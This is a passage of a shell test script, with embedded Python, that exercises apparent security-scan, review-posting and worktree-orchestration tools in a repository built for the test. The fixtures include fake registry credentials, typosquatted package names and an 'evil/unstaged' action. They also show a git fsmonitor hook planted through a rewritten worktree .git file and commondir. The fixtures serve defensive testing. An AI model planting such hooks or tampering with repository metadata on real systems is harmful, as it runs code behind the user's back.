    check('.' + P + '.pem' in creds and 'certs/.' + P + '.key' in creds, 'S40 a dot-led key named for a machine printed the machine')
    check(envmode in creds, 'S41 a dotenv mode file was printed as a host')
    tsv = raw.lower()
    check('cd@' not in tsv and 'ss@' not in tsv, 'S20 a password fragment reached the detail file')
    check(len([h for h in at('min.json') if h['kind'] == 'email']) == 1 and any(h['shown'] == P + '.' + dom for h in at('min.json')), 'S34 a pathless URL swallowed the address after it')
    check(len([h for h in at('addr.txt') if h['kind'] == 'email']) == 2, 'N31 a sip: or email: address taken for a login')
    check(any(h['shape'] == 'path' for h in at('cfg/.' + P + '.' + dom + '/a.txt')) and at('cfg/.' + P + '.yml'), 'S35 a segment starting with a dot was not redacted')
    check(not [h for h in at('app.py') if h['kind'] in ('host', 'email')], 'S21 a property after a control word or a receiver taken for a host')
    b6shown = 'b6/' + P + '.' + dom + '/' + P + '.' + dom + '/' + P + '.' + dom + '.txt'
    check(len([h for h in at(b6shown) if h['kind'] == 'host']) == 2, 'B6 a host repeated in two cases or two hosts in one path miscounted')
    check(clean(p), 'a local part, a full host or a value reached the --identities output')
    p, out = scan('--domains')
    ds = [x['domain'] for x in out['domains']['identities']] if out else []
    check(p.returncode == 0 and P + ' (machine name)' in ds, 'S19 a two-label machine name under an unlisted suffix was not printed by class')
    check(out and [x['count'] for x in out['domains']['identities'] if x['domain'] == P + ' (machine name)'] == [2], 'S36 a machine name under two letters that are no country code was not printed by class')
    check(out and out['domains']['remotes'] == sorted([dom, pushdom]), 'S24 the push URL was not read')
    check(clean(p, [nas]), 'a local part, a machine name or a full host reached the --domains output')
    br = g('symbolic-ref', '--short', 'HEAD').strip()
    g('checkout', '-q', '--orphan', 'zzunborn')
    p, out = scan('--identities', '--internal', dom)
    check(p.returncode == 0 and out and [h for h in out['hits'] if h['path']] and all(h['at_head'] is None for h in out['hits']), 'S27 an unborn HEAD with refs was compared')
    check(clean(p), 'a local part, a full host or a value reached the output with an unborn HEAD')
    g('checkout', '-q', '-f', br); tree = g('rev-parse', 'HEAD^{tree}').strip()
    obj = os.path.join(r, '.git', 'objects', tree[:2], tree[2:]); os.chmod(obj, stat.S_IWRITE); os.remove(obj)
    p, out = scan('--identities', '--internal', dom)
    check(p.returncode == 3 and out and 'git could not list HEAD' in (out['incomplete_reason'] or '') and [h for h in out['hits'] if h['path']]
          and all(h['at_head'] is None for h in out['hits']), 'B8 a HEAD that could not be listed was compared')
    check(clean(p), 'a local part, a full host or a value reached the output with HEAD unlisted')
finally:
    shutil.rmtree(t, **({'onexc': writable} if sys.version_info >= (3, 12) else {'onerror': writable}))
assert not bad, 'failed: ' + '; '.join(bad)
print('OK security history scan on the inputs of the closing review of #210, each named on failure, no local part, full host or value in any output')"

# atk:security's supply-chain scan on a repository built here from tests/security-fixtures/supply-chain/,
# with every login it must keep out assembled from parts: each candidate of fork 3 of the design at
# its rule, path and line; an action in a flow mapping, at its key's indent, quoted, a local one and an
# image; an expression inside a block scalar, after a shell comment included, and on a continued line;
# a host with its login taken out, an scp address and a raw password among them; an ecosystem and a CI
# system it does not read named under not_scanned; the index read rather than the working tree, with
# the user's settings and pathspec variables changing nothing; an anchor, a flow sequence past its line
# and a manifest that is not JSON each named and exit 3, the other candidates unchanged; no login and no
# line of a manifest in either stream; and a bad argument or a directory outside a repository exit 2
python3 -c "
import json, os, pathlib, shutil, stat, subprocess, sys, tempfile
script = os.path.abspath('plugins/atk/skills/security/scripts/supply-chain-scan.mjs')
fx = os.path.abspath('tests/security-fixtures/supply-chain')
e, a = chr(61), chr(39)
user, pw, tok = 'zzus' + 'er1', 'zzpa' + 'ss1', 'ZZNPM' + 'TOKEN' + 'X' * 20
logins = [user, pw, tok, user + ':' + pw]
t = tempfile.mkdtemp(); r = os.path.join(t, 'repo'); os.makedirs(r)
# no GIT_DIR, GIT_INDEX_FILE or other GIT_ variable a hook exports may point git at another repository
env0 = {k: v for k, v in os.environ.items() if not k.startswith('GIT_')}
def g(*x):
    return subprocess.run(['git', '-C', r] + list(x), check=True, capture_output=True, text=True, encoding='utf-8', env=env0).stdout
def put(p, s, enc='utf-8'):
    os.makedirs(os.path.dirname(os.path.join(r, p)), exist_ok=True)
    open(os.path.join(r, p), 'w', encoding=enc, newline='').write(s)
def copy(src, dst):
    put(dst, open(os.path.join(fx, src), encoding='utf-8').read())
def scan(cwd, *args, env=None):
    p = subprocess.run(['node', script] + list(args), capture_output=True, text=True, encoding='utf-8', cwd=cwd, env=env or env0, timeout=120)
    return p, (json.loads(p.stdout) if p.stdout else None)
def writable(fn, path, _):
    os.chmod(path, stat.S_IWRITE); fn(path)
try:
    g('init', '-q'); g('config', 'user.email', 'p@x'); g('config', 'user.name', 'p'); g('config', 'commit.gpgsign', 'false')
    copy('workflow-pr-target.yml', '.github/workflows/pr-target.yml'); copy('workflow-flow-and-lists.yml', '.github/workflows/flow.yml')
    copy('action-composite.yml', '.github/actions/build/action.yml')
    copy('npm-app-package.json', 'app/package.json'); copy('npm-app-package-lock.json', 'app/package-lock.json')
    put('app/.npmrc', 'registry' + e + 'https://' + user + ':' + pw + '@npm.corp.example/' + chr(10) + '//npm.corp.example/:_authToken' + e + tok + chr(10))
    put('tool/package.json', '{ ' + chr(34) + 'dependencies' + chr(34) + ': { ' + chr(34) + 'chalk' + chr(34) + ': ' + chr(34) + '^5' + chr(34) + ' } }' + chr(10))
    put('web/package.json', '{ ' + chr(34) + 'dependencies' + chr(34) + ': { ' + chr(34) + 'react' + chr(34) + ': ' + chr(34) + '^19' + chr(34) + ' } }' + chr(10)); put('web/pnpm-lock.yaml', 'lockfileVersion: 9' + chr(10))
    put('svc/requirements.txt', '--extra-index-url https://' + user + ':' + pw + '@pypi.corp.example/simple' + chr(10) + 'flask' + e + e + '3.0' + chr(10) + 'reqeusts' + e + e + '2.0  # a comment' + chr(10) + 'git+https://host.example/org/pkg.git#egg' + e + 'pkg' + chr(10) + '-r ../shared/base.in' + chr(10) + '-c https://' + user + ':' + pw + '@h.example/c.txt' + chr(10) + '-r //' + user + ':' + pw + '@h2.example/r.txt' + chr(10) + '-r ' + chr(34) + 'https://' + user + ':' + pw + '@h3.example/q.txt' + chr(34) + chr(10))
    put('svc2/requirements-prod.txt', 'flask' + e + e + '3.0 ' + chr(92) + chr(10) + '    --hash' + e + 'sha256:' + 'a' * 64 + chr(10))
    put('svc3/pip.conf', '[global]' + chr(10) + 'extra-index-url ' + e + chr(10) + '    https://' + user + '@mirror2.corp.example/simple' + chr(10) + '    https://pypi.org/simple' + chr(10) + '    ' + user + ':' + pw + chr(10))
    copy('pyproject.toml.txt', 'svc3/pyproject.toml'); put('svc4/requirements/base.txt', 'reqeusts' + chr(10))
    put('go.mod', 'module x' + chr(10)); put('.gitlab-ci.yml', 'a: 1' + chr(10)); put('Dockerfile', 'FROM alpine' + chr(10))
    put('vendor/node_modules/x/package.json', '{}' + chr(10))
    # a workflow named for what rule 9 keeps unread, one whose name git would quote, and one with a
    # tab on a blank and a comment line, an image behind a login and an image pinned to a digest
    put('.github/workflows/secrets.yml', 'on: push' + chr(10)); wq = '.github/workflows/' + chr(233) + '-build.yml'
    put(wq, 'on: push' + chr(10) + 'permissions: {}' + chr(10) + 'jobs:' + chr(10) + '  a:' + chr(10) + '    steps:' + chr(10) + '      - uses: actions/cache@v4' + chr(10))
    put('.github/workflows/docker.yml', 'on: push' + chr(10) + 'permissions: {}' + chr(10) + chr(9) + chr(10) + 'jobs:' + chr(10) + '  a:' + chr(10) + chr(9) + '# note' + chr(10) + '    steps:' + chr(10)
        + '      - uses: docker://' + user + ':pa/' + pw + '@reg.example/img:1' + chr(10) + '      - uses: docker://alpine@sha256:' + 'a' * 64 + chr(10))
    put('bom/package.json', chr(65279) + '{ ' + chr(34) + 'dependencies' + chr(34) + ': { ' + chr(34) + 'chalk' + chr(34) + ': ' + chr(34) + '^5' + chr(34) + ' } }' + chr(10))
    blob = subprocess.run(['git', '-C', r, 'hash-object', '-w', '--stdin'], input='../app/package.json', capture_output=True, text=True, check=True, env=env0).stdout.strip()
    g('add', '-A'); g('update-index', '--add', '--cacheinfo', '120000,' + blob + ',link/package.json'); g('commit', '-qm', '1')
    p, out = scan(r)
    assert p.returncode == 0 and out['complete'], 'the scan did not finish: %s %s %s' % (p.returncode, p.stderr, out and out['incomplete_reason'])
    got = sorted((h['rule'], h['path'], h['line']) for h in out['hits'])
    pr, fl, ac = '.github/workflows/pr-target.yml', '.github/workflows/flow.yml', '.github/actions/build/action.yml'
    want = sorted([('pull-request-target', pr, 5), ('no-permissions', pr, 9), ('action-not-pinned', pr, 12), ('pull-request-target-checks-out-head', pr, 14),
                   ('event-in-run', pr, 20), ('event-in-run', pr, 21), ('no-permissions', pr, 23), ('action-not-pinned', pr, 24), ('secrets-inherit', pr, 25),
                   ('event-in-run', pr, 31), ('pull-request-target-checks-out-head', pr, 31),
                   ('pull-request-target-checks-out-head', pr, 39), ('pull-request-target-checks-out-head', pr, 40), ('event-in-run', pr, 40),
                   ('action-not-pinned', wq, 6), ('action-not-pinned', '.github/workflows/docker.yml', 8), ('no-lockfile', 'bom/package.json', None),
                   ('typosquat', 'svc4/requirements/base.txt', 1), ('no-hashes', 'svc4/requirements/base.txt', None),
                   ('action-not-pinned', fl, 10), ('action-not-pinned', fl, 11), ('action-not-pinned', fl, 13), ('event-in-run', fl, 16),
                   ('action-not-pinned', ac, 7), ('event-in-run', ac, 9),
                   ('install-script', 'app/package-lock.json', 12), ('private-registry-unscoped', 'app/package.json', 5), ('private-registry-unscoped', 'app/package.json', 6),
                   ('typosquat', 'app/package.json', 6), ('private-registry-unscoped', 'app/package.json', 10), ('no-lockfile', 'tool/package.json', None),
                   ('extra-index-url', 'svc/requirements.txt', 1), ('typosquat', 'svc/requirements.txt', 3), ('no-hashes', 'svc/requirements.txt', None),
                   ('extra-index-url', 'svc3/pip.conf', 3), ('extra-index-url', 'svc3/pip.conf', 4),
                   ('typosquat', 'svc3/pyproject.toml', 6), ('extra-index-url', 'svc3/pyproject.toml', 10), ('typosquat', 'svc3/pyproject.toml', 14),
                   ('typosquat', 'svc3/pyproject.toml', 17)])
    assert got == want, 'candidates %s, expected %s' % (got, want)
    by = {(h['rule'], h['path'], h['line']): h for h in out['hits']}
    assert (by[('action-not-pinned', pr, 12)]['action'], by[('action-not-pinned', pr, 12)]['ref']) == ('actions/checkout', 'v4'), 'an action or its ref was wrong'
    assert by[('action-not-pinned', '.github/workflows/docker.yml', 8)]['action'] == 'docker://reg.example/img:1', 'an image kept its login'
    assert by[('typosquat', 'app/package.json', 6)]['like'] == 'express' and by[('typosquat', 'svc/requirements.txt', 3)]['like'] == 'requests', 'a typosquat named the wrong package'
    hosts = sorted(h['host'] for h in out['hits'] if 'host' in h)
    assert hosts == ['mirror.corp.example', 'mirror2.corp.example', 'npm.corp.example', 'npm.corp.example', 'npm.corp.example', 'pypi.corp.example', 'pypi.org'], 'hosts %s' % hosts
    ns = {n['name']: n['paths'] for n in out['not_scanned']}
    assert ns == {'GitLab CI': ['.gitlab-ci.yml'], 'Go modules': ['go.mod'], 'container images (Dockerfile)': ['Dockerfile'],
                  'install scripts in pnpm-lock.yaml': ['web/pnpm-lock.yaml'], 'tracked node_modules': ['vendor/node_modules'],
                  'a file rule 9 names, not opened': ['.github/workflows/secrets.yml'], 'a symbolic link, not followed': ['link/package.json'], 'a requirements file reached by -r or -c, not read': ['shared/base.in'],
                  'a requirements file reached by -r or -c from a URL, not read': ['h.example', 'h2.example', 'h3.example']}, 'not_scanned %s' % ns
    pop = out['scanned']['popular_names']
    rows = [x.split(chr(9)) for x in open('plugins/atk/skills/security/references/popular-packages.tsv', encoding='utf-8').read().split(chr(10))[1:] if x]
    dates = sorted(x[2] for x in rows if x[2])
    assert (pop['npm'], pop['pypi']) == (sum(x[0] == 'npm' for x in rows), sum(x[0] == 'pypi' for x in rows)) and pop['oldest_checked'] == (dates[0] if dates else None) and pop['unchecked'] == len(rows) - len(dates), 'the popular names were miscounted: %s' % pop
    assert not any(v in p.stdout + p.stderr for v in logins), 'a login reached the output'
    for f in ('app/.npmrc', 'svc/requirements.txt', 'svc3/pip.conf', 'svc3/pyproject.toml'):
        for line in open(os.path.join(r, f), encoding='utf-8').read().split(chr(10)):
            assert len(line.strip()) < 8 or line.strip() not in p.stdout, 'a line of %s reached the output' % f
    # the index is read, not the working tree, whatever the user configured
    put(fl, open(os.path.join(r, fl), encoding='utf-8').read() + '    - uses: evil/unstaged@v1' + chr(10)); os.remove(os.path.join(r, 'app/.npmrc'))
    for k, v in (('core.quotePath', 'true'), ('color.ui', 'always'), ('diff.noprefix', 'true')):
        g('config', k, v)
    # and whatever a hook exports: another repository and another index named in the environment
    other = os.path.join(t, 'other'); subprocess.run(['git', 'init', '-q', other], check=True, capture_output=True, env=env0)
    p2, out2 = scan(os.path.join(r, 'svc'), env=dict(env0, GIT_LITERAL_PATHSPECS='1', GIT_ICASE_PATHSPECS='1',
                    GIT_DIR=os.path.join(other, '.git'), GIT_INDEX_FILE=os.path.join(t, 'no-index')))
    assert p2.returncode == 0 and out2 == out, 'the working tree or the user settings changed the result'
    # a workflow the line reader cannot read, without hanging on it, and a manifest, a lockfile or a
    # requirements file it cannot read, each leave the scan incomplete
    g('checkout', '--', fl, 'app/.npmrc'); copy('workflow-anchor.yml', '.github/workflows/anchor.yml'); copy('workflow-multiline-flow.yml', '.github/workflows/multiline.yml')
    put('.github/workflows/flowbad.yml', 'on: push' + chr(10) + 'jobs:' + chr(10) + '  a:' + chr(10) + '    runs-on: [self-hosted, ' + chr(36) + '{{ matrix.os }}]' + chr(10))
    put('bad/package.json', '{ not json' + chr(10)); put('bad/package-lock.json', '{' + chr(10)); put('svc5/requirements.txt', 'flask' + chr(10), 'utf-16')
    g('add', '-A'); g('commit', '-qm', '2')
    p3, out3 = scan(r)
    why = out3['incomplete_reason'] or ''
    assert p3.returncode == 3 and not out3['complete'], 'an unreadable file did not exit 3: %s' % p3.returncode
    for f in ('.github/workflows/anchor.yml: the line reader could not read it: an anchor', '.github/workflows/multiline.yml: the line reader could not read it: a flow sequence runs past its line',
              '.github/workflows/flowbad.yml: the line reader could not read it: a flow collection it cannot read', 'bad/package.json: not valid JSON', 'bad/package-lock.json: not valid JSON',
              'svc5/requirements.txt: not UTF-8 text, not read'):
        assert f in why, 'not named as unread: %s in %s' % (f, why)
    assert sorted((h['rule'], h['path'], h['line']) for h in out3['hits']) == want,'an unread file changed the other candidates'
    outside = os.path.join(t, 'outside'); os.makedirs(outside)
    for cwd, args in ((r, ['--bogus']), (r, ['.']), (outside, [])):
        p, _ = scan(cwd, *args)
        assert p.returncode == 2 and not p.stdout and p.stderr.startswith('supply-chain-scan: '), 'not refused with exit 2: %s %s' % (args, p.stderr)
    lib = pathlib.Path('plugins/atk/skills/security/scripts/lib/package-candidates.mjs').resolve().as_uri()
    cases = [('git@github.com:org/x.git', 'github.com'), ('https://u:' + 'p@H.example:8443/x', 'h.example:8443'), ('u:' + 'p@h.example/simple', 'h.example'),
             ('ssh://git@h.example/x', 'h.example'), ('https://u:pa/ss@h.example/x', None), (chr(36) + '{REGISTRY}', None), ('https://h.example/@scope/x', None),
             ('https://u:' + 'pw/@h.example/x', None), ('name:' + 'secret', None), ('h.example:8080', 'h.example:8080'),
             ('https://user:' + '1234/x@h.example/', None), ('https://ab/' + 'cd@h.example/x', None), ('https://u:' + 'a@b/c@h.example/', None)]
    js = 'import { hostOf } from ' + a + lib + a + '; console.log(JSON.stringify(' + json.dumps([c[0] for c in cases]) + '.map(hostOf)))'
    h = subprocess.run(['node', '--input-type' + e + 'module', '-e', js], capture_output=True, text=True, encoding='utf-8')
    assert h.returncode == 0 and json.loads(h.stdout) == [c[1] for c in cases], 'hostOf: %s %s' % (h.stdout, h.stderr)
    # a Python name is compared with each run of ., _ and - as one -, whatever the mix
    js = ('import { pythonCandidates } from ' + a + lib + a + '; const out = []; pythonCandidates(new Map([[' + a + 'requirements.txt' + a + ', '
          + json.dumps('Reqe-_sts' + e + e + '1' + chr(10) + 'Flask.-_Login' + e + e + '1' + chr(10)) + ']]), new Set([' + a + 'requirements.txt' + a + ']), '
          + '{ pypi: new Set([' + a + 'requests' + a + ', ' + a + 'flask-loginx' + a + ']) }, (c) => out.push(c), () => {}); console.log(JSON.stringify(out.filter((c) => c.rule ' + e + e + e + ' ' + a + 'typosquat' + a + ').map((c) => c.package)))')
    h = subprocess.run(['node', '--input-type' + e + 'module', '-e', js], capture_output=True, text=True, encoding='utf-8')
    assert h.returncode == 0 and json.loads(h.stdout) == ['reqe-sts', 'flask-login'], 'pyName: %s %s' % (h.stdout, h.stderr)
finally:
    shutil.rmtree(t, **({'onexc': writable} if sys.version_info >= (3, 12) else {'onerror': writable}))
print('OK security supply-chain scan, %d candidates, reads the index whatever the user configured, an unreadable workflow or manifest exits 3, no login or line in the output' % len(want))"

# atk:review's post-review on a repository built here, with a stand-in for gh on the PATH that
# records what it was sent and sends nothing: a context line and a changed line anchored, a line
# outside every hunk and a file the diff does not touch refused with the nearest added line and
# nothing sent; one review created with the commit, the event, side RIGHT and a body whose backticks,
# quotes and details block arrive intact; the read back taken from every page of the pull
# request's comments, keeping only the posted review's, since the review's own endpoint answers line
# null; a body opening with its id in bold landed; a comment read back on another line, and GitHub
# refusing the review, each exit 3; a pull request head that moved since the review, or that could
# not be read, exit 3 with nothing sent; APPROVE posted under --approve with blocking 0 and no
# BLOCKING comment; and a spec that does not hold, B1 against a body opening B10 or **B10, APPROVE
# without --approve, --approve with another event, APPROVE over a BLOCKING comment, APPROVE with a
# BLOCKING finding kept off the thread, and blocking below the BLOCKING comments among them, exit 2
python3 -c "
import json, os, shutil, stat, subprocess, sys, tempfile
script = os.path.abspath('plugins/atk/skills/review/scripts/post-review.mjs')
t = tempfile.mkdtemp(); r = os.path.join(t, 'repo'); os.makedirs(r); fake = os.path.join(t, 'fake'); os.makedirs(fake); bin_ = os.path.join(t, 'bin'); os.makedirs(bin_)
env0 = {k: v for k, v in os.environ.items() if not k.startswith('GIT_')}
def g(*x):
    return subprocess.run(['git', '-C', r] + list(x), check=True, capture_output=True, text=True, env=env0).stdout.strip()
def put(p, lines):
    open(os.path.join(r, p), 'w').write(''.join(l + chr(10) for l in lines))
gh = ['#!' + sys.executable, 'import json, os, sys', 'd = os.environ[' + repr('FAKE_GH') + ']; a = sys.argv[1:]',
      'open(os.path.join(d, ' + repr('calls') + '), ' + repr('a') + ').write(json.dumps(a) + chr(10))',
      'if ' + repr('--input') + ' in a:',
      '    p = json.load(open(a[a.index(' + repr('--input') + ') + 1]))',
      '    if os.environ.get(' + repr('FAKE_GH_REFUSE') + '): print(json.dumps({' + repr('message') + ': ' + repr('Unprocessable Entity') + ', ' + repr('errors') + ': [' + repr('Can not request changes on your own pull request') + ']})); sys.stderr.write(' + repr('gh: Unprocessable Entity (HTTP 422)') + ' + chr(10)); sys.exit(1)',
      '    json.dump(p, open(os.path.join(d, ' + repr('payload.json') + '), ' + repr('w') + ')); print(json.dumps({' + repr('id') + ': 7, ' + repr('html_url') + ': ' + repr('https://github.example/r/7') + '}))',
      'elif len(a) == 2 and a[1].split(' + repr('/') + ')[-2] == ' + repr('pulls') + ':',
      '    if os.environ.get(' + repr('FAKE_GH_HEAD_FAIL') + '): sys.stderr.write(' + repr('gh: Not Found (HTTP 404)') + ' + chr(10)); sys.exit(1)',
      '    print(json.dumps({' + repr('head') + ': {' + repr('sha') + ': os.environ[' + repr('FAKE_GH_HEAD') + ']}}))',
      'elif ' + repr('/reviews/') + ' in a[-1]:',
      '    p = json.load(open(os.path.join(d, ' + repr('payload.json') + ')))',
      '    print(json.dumps([{' + repr('path') + ': c[' + repr('path') + '], ' + repr('line') + ': None, ' + repr('original_line') + ': None, ' + repr('body') + ': c[' + repr('body') + ']} for c in p[' + repr('comments') + ']]))',
      'else:',
      '    p = json.load(open(os.path.join(d, ' + repr('payload.json') + ')))',
      '    s = int(os.environ.get(' + repr('FAKE_GH_SHIFT') + ', ' + repr('0') + '))',
      '    old = [{' + repr('pull_request_review_id') + ': 6, ' + repr('path') + ': c[' + repr('path') + '], ' + repr('line') + ': c[' + repr('line') + '], ' + repr('body') + ': c[' + repr('body') + ']} for c in p[' + repr('comments') + ']]',
      '    print(json.dumps(old + [{' + repr('pull_request_review_id') + ': 7, ' + repr('path') + ': c[' + repr('path') + '], ' + repr('line') + ': c[' + repr('line') + '] + s, ' + repr('body') + ': c[' + repr('body') + ']} for c in p[' + repr('comments') + ']]))']
open(os.path.join(bin_, 'gh'), 'w').write(chr(10).join(gh) + chr(10)); os.chmod(os.path.join(bin_, 'gh'), 0o755)
def run(spec, *extra, **envx):
    sp = os.path.join(t, 'spec.json'); json.dump(spec, open(sp, 'w'))
    if os.path.exists(os.path.join(fake, 'calls')): os.remove(os.path.join(fake, 'calls'))
    e = dict(env0, PATH=bin_ + os.pathsep + env0['PATH'], FAKE_GH=fake, FAKE_GH_HEAD=spec.get('commit', '') if spec else '')
    e.update(envx)
    p = subprocess.run(['node', script, sp] + list(extra), cwd=r, capture_output=True, text=True, env=e)
    return p, (json.loads(p.stdout) if p.stdout else None), os.path.exists(os.path.join(fake, 'calls'))
bad = []
def check(ok, msg):
    if not ok: bad.append(msg)
try:
    g('init', '-q', '-b', 'main'); g('config', 'user.email', 't@example.invalid'); g('config', 'user.name', 't')
    put('a.txt', ['line %d' % i for i in range(1, 31)]); put('b.txt', ['same']); g('add', '-A'); g('commit', '-qm', 'base'); base = g('rev-parse', 'HEAD')
    put('a.txt', ['line %d' % i if i != 15 else 'changed' for i in range(1, 31)] + ['added 31']); g('add', '-A'); g('commit', '-qm', 'head'); head = g('rev-parse', 'HEAD')
    body = 'B1 ' + chr(96) + 'x' + chr(96) + ' ' + chr(34) + 'q' + chr(34) + ' ' + chr(39) + 's' + chr(39) + ' <details><summary>a</summary>' + chr(36) + '(no)</details>'
    spec = {'repo': 'o/n', 'pr': 5, 'base': base, 'commit': head, 'event': 'REQUEST_CHANGES', 'blocking': 1, 'body': 'atk:review #5 @ x, whole',
            'comments': [{'id': 'B1', 'path': 'a.txt', 'line': 15, 'body': body}, {'id': 'S1', 'path': 'a.txt', 'line': 12, 'body': 'S1 context line'},
                         {'id': 'N1', 'path': 'a.txt', 'line': 2, 'body': 'N1 far'}, {'id': 'N2', 'path': 'b.txt', 'line': 1, 'body': 'N2 untouched'}]}
    p, out, called = run(spec, '--post')
    check(p.returncode == 3 and not called and not out['posted'], 'an unanchored line did not stop the post: %s %s' % (p.returncode, called))
    check([(a['id'], a['anchored'], a['nearest']) for a in out['anchors']] == [('B1', True, 15), ('S1', True, 15), ('N1', False, 15), ('N2', False, None)], 'anchors: %s' % out['anchors'])
    spec['comments'] = spec['comments'][:2]
    p, out, called = run(spec)
    check(p.returncode == 0 and not called and out['mode'] == 'check', 'a check sent something or failed: %s %s' % (p.returncode, p.stderr))
    p, out, called = run(spec, '--post')
    sent = json.load(open(os.path.join(fake, 'payload.json')))
    check(p.returncode == 0 and out['posted'] and out['review_id'] == 7 and all(l['landed'] for l in out['landed']), 'post: %s %s %s' % (p.returncode, out, p.stderr))
    calls = [json.loads(l) for l in open(os.path.join(fake, 'calls'))]
    check(calls[-1] == ['api', '--paginate', 'repos/o/n/pulls/5/comments?per_page=100'], 'read back not from every page of the pull request comments: %s' % calls[-1])
    check(calls[0] == ['api', 'repos/o/n/pulls/5'] and out['head'] == head, 'the head was not read before posting: %s %s' % (calls[0], out['head']))
    sent_posts = lambda: [c for c in (json.loads(l) for l in open(os.path.join(fake, 'calls'))) if '--input' in c]
    p, out, _ = run(spec, '--post', FAKE_GH_HEAD='f' * 40)
    check(p.returncode == 3 and not out['posted'] and not sent_posts() and out['head'] == 'f' * 40 and 'head moved' in out['error'], 'a moved head did not stop the post: %s %s' % (p.returncode, out))
    p, out, _ = run(spec, '--post', FAKE_GH_HEAD_FAIL='1')
    check(p.returncode == 3 and not out['posted'] and not sent_posts() and out['head'] is None, 'an unread head did not stop the post: %s %s' % (p.returncode, out))
    ok = dict(spec, event='APPROVE', blocking=0, comments=[spec['comments'][1]])
    p, out, _ = run(ok, '--post', '--approve')
    approved = json.load(open(os.path.join(fake, 'payload.json')))
    check(p.returncode == 0 and out['posted'] and approved['event'] == 'APPROVE', 'an approval asked for was not posted: %s %s %s' % (p.returncode, out, p.stderr))
    check(sent['commit_id'] == head and sent['event'] == 'REQUEST_CHANGES' and sent['comments'][0] == {'path': 'a.txt', 'line': 15, 'side': 'RIGHT', 'body': body}, 'payload: %s' % sent)
    p, out, _ = run(spec, '--post', FAKE_GH_SHIFT='1')
    check(p.returncode == 3 and out['posted'] and not any(l['landed'] for l in out['landed']), 'a comment on another line read as landed: %s' % out)
    bold = dict(spec, comments=[spec['comments'][0], dict(spec['comments'][1], body='**S1 ' + chr(183) + ' SHOULD FIX** ' + chr(0x2014) + ' title')])
    p, out, _ = run(bold, '--post')
    check(p.returncode == 0 and all(l['landed'] for l in out['landed']), 'a body opening **S1 refused or not read back: %s %s %s' % (p.returncode, out, p.stderr))
    p, out, _ = run(spec, '--post', FAKE_GH_REFUSE='1')
    check(p.returncode == 3 and not out['posted'] and 'own pull request' in out['error'], 'a refused review read as posted: %s' % out)
    one = lambda **kw: dict(spec, **kw)
    c0 = spec['comments'][0]
    for name, s, extra in (('no spec', None, []), ('APPROVE without --approve', one(event='APPROVE', blocking=0, comments=[spec['comments'][1]]), []),
                           ('--approve with COMMENT', one(event='COMMENT'), ['--approve']), ('APPROVE over B1', one(event='APPROVE'), ['--approve']),
                           ('APPROVE with a BLOCKING kept off the thread', one(event='APPROVE', blocking=1, comments=[spec['comments'][1]]), ['--approve']),
                           ('blocking below the BLOCKING comments', one(blocking=0), []), ('no blocking count', {k: v for k, v in spec.items() if k != 'blocking'}, []),
                           ('unknown commit', one(commit='0' * 40), []),
                           ('bad id', one(comments=[dict(c0, id='X1')]), []), ('B1 body opening B10', one(comments=[dict(c0, body='B10 other')]), []),
                           ('B1 body opening **B10', one(comments=[dict(c0, body='**B10** other')]), []), ('B1 body opening *B1', one(comments=[dict(c0, body='*B1 other')]), []),
                           ('path leaves', one(comments=[dict(c0, path='../a.txt')]), []), ('extra argument', spec, ['--bogus'])):
        if s is None:
            p = subprocess.run(['node', script], cwd=r, capture_output=True, text=True, env=env0)
        else:
            p, _, _ = run(s, *extra)
        check(p.returncode == 2 and not p.stdout and p.stderr.startswith('post-review: '), 'not refused with exit 2: %s %s' % (name, p.stderr))
finally:
    shutil.rmtree(t, ignore_errors=True)
assert not bad, 'failed: ' + '; '.join(bad)
print('OK review post-review checks every line against the diff, sends nothing when one is outside it or the head moved, approves only under --approve with no BLOCKING finding open, posts one review intact, and reads each comment back')"

# The git behaviour atk:orchestrate's checks after a job rest on, in plugins/atk/skills/orchestrate/
# references/worktrees.md: an ignored directory is one listing line, so the run directory is hashed
# on its own; a nested repository is one line ending in /, so it is named rather than compared; a
# worktree whose .git file a job rewrote runs that job's fsmonitor on the next git status, and does
# not once --git-dir is the recorded line, which is why the file is read first; a rewritten commondir
# beside that line still leads a --git-dir pin alone to a planted fsmonitor, and does not once
# GIT_COMMON_DIR is pinned too; and hash-object applies a clean filter unless --no-filters is given.
# Names are built from pieces, as above
python3 -c "
import os, shutil, subprocess, tempfile
G = '.' + 'git'
t = tempfile.mkdtemp(); m, w = os.path.join(t, 'm'), os.path.join(t, 'w')
g = lambda d, *a: subprocess.run(['git', '-C', d] + list(a), capture_output=True, text=True)
g(t, 'init', '-q', m); g(m, 'config', 'user.email', 'p@x'); g(m, 'config', 'user.name', 'p')
open(os.path.join(m, G + 'ignore'), 'w').write('d/' + chr(10)); g(m, 'add', '-A'); g(m, 'commit', '-qm', 'root')
os.makedirs(os.path.join(m, 'd', 'run1')); open(os.path.join(m, 'd', 'run1', 'p.md'), 'w').write('x')
g(t, 'init', '-q', os.path.join(m, 'sub'))
lines = g(m, 'status', '--porcelain', '--untracked-files=all', '--ignored=matching').stdout.splitlines()
assert '!! d/' in lines and '?? sub/' in lines, 'listing: %s' % lines
open(os.path.join(m, G + 'attributes'), 'w').write('*.txt filter=up' + chr(10)); g(m, 'config', 'filter.up.clean', 'tr a-z A-Z')
open(os.path.join(m, 'a.txt'), 'w').write('abc' + chr(10))
h = lambda *a: g(m, 'hash-object', *a, 'a.txt').stdout
assert h() != h('--no-filters'), 'hash-object applied no filter, or --no-filters did not skip it'
g(m, 'worktree', 'add', '-q', w, '-b', 'w')
recorded = open(os.path.join(w, G)).read().split(': ', 1)[1].strip()
x = os.path.join(w, 'x'); g(t, 'init', '-q', '--bare', x); g(x, 'config', 'core.bare', 'false')
mark = os.path.join(t, 'ran'); s = os.path.join(t, 'fsm.sh')
open(s, 'w').write('#!/bin/sh' + chr(10) + 'touch ' + mark + chr(10)); os.chmod(s, 0o755)
g(x, 'config', 'core.fsmonitor', s); open(os.path.join(w, G), 'w').write('gitdir: ./x' + chr(10))
subprocess.run(['git', '--git-dir=' + recorded, '--work-tree=' + w, 'status', '--porcelain'], capture_output=True, cwd=w)
assert not os.path.exists(mark), 'git with the recorded --git-dir ran the planted fsmonitor'
g(w, 'status', '--porcelain')
assert os.path.exists(mark), 'a rewritten worktree file no longer leads git status to the planted fsmonitor'
open(os.path.join(w, G), 'w').write('gitdir: ' + recorded + chr(10)); os.remove(mark)
common = os.path.realpath(os.path.join(m, G)); y = os.path.join(t, 'y'); g(t, 'clone', '-q', '--bare', m, y)
g(y, 'config', 'core.bare', 'false'); g(y, 'config', 'core.fsmonitor', s)
open(os.path.join(recorded, 'commondir'), 'w').write(y + chr(10))
